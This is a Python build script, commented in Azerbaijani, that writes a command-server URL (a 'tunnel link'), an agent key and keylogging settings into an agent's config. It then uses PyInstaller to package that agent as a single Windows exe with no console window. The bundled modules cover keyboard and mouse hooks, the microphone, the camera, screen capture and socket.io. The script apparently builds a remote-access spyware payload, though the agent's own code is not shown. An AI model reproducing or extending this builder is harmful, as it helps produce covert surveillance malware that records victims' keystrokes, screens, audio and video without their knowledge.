#!/usr/bin/env python3
"""Agent-i exe kimi yigir ve server unvanini config-e yazir."""
import os
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
AGENT = os.path.abspath(os.path.join(HERE, "..", "agent"))
CONFIG = os.path.join(AGENT, "config.py")


def ask(p, d=""):
    v = input(f"{p}" + (f" [{d}]" if d else "") + ": ").strip()
    return v or d


def main():
    url = ask("Server unvani (tunel linki)", "http://127.0.0.1:8000").rstrip("/")
    key = ask("Agent key (server/app.py ile eyni)", "CHANGE-THIS-AGENT-KEY")
    name = ask("Fayl adi", "NexAgent")

    with open(CONFIG, "w", encoding="utf-8") as f:
        f.write(f'SERVER_URL = "{url}"\nAGENT_KEY = "{key}"\n'
                "RECONNECT_DELAY = 10\nKEYLOG_FLUSH = 5\n")
    print(f"[+] config.py yazildi")

    cmd = [sys.executable, "-m", "PyInstaller", "--onefile", "--noconsole",
           "--name", name, "--distpath", os.path.join(HERE, "dist"),
           "--workpath", os.path.join(HERE, "build"), "--specpath", HERE,
           "--paths", AGENT,
           "--hidden-import", "pynput.keyboard._win32",
           "--hidden-import", "pynput.mouse._win32",
           "--hidden-import", "sounddevice", "--hidden-import", "cv2",
           "--hidden-import", "mss",
           "--collect-submodules", "engineio", "--collect-submodules", "socketio",
           os.path.join(AGENT, "agent.py")]

    print("[*] Build baslayir, 1-3 deqiqe...")
    subprocess.run(cmd, check=True, cwd=AGENT)
    print(f"[+] HAZIR: {os.path.join(HERE, 'dist', name + '.exe')}")


if __name__ == "__main__":
    main()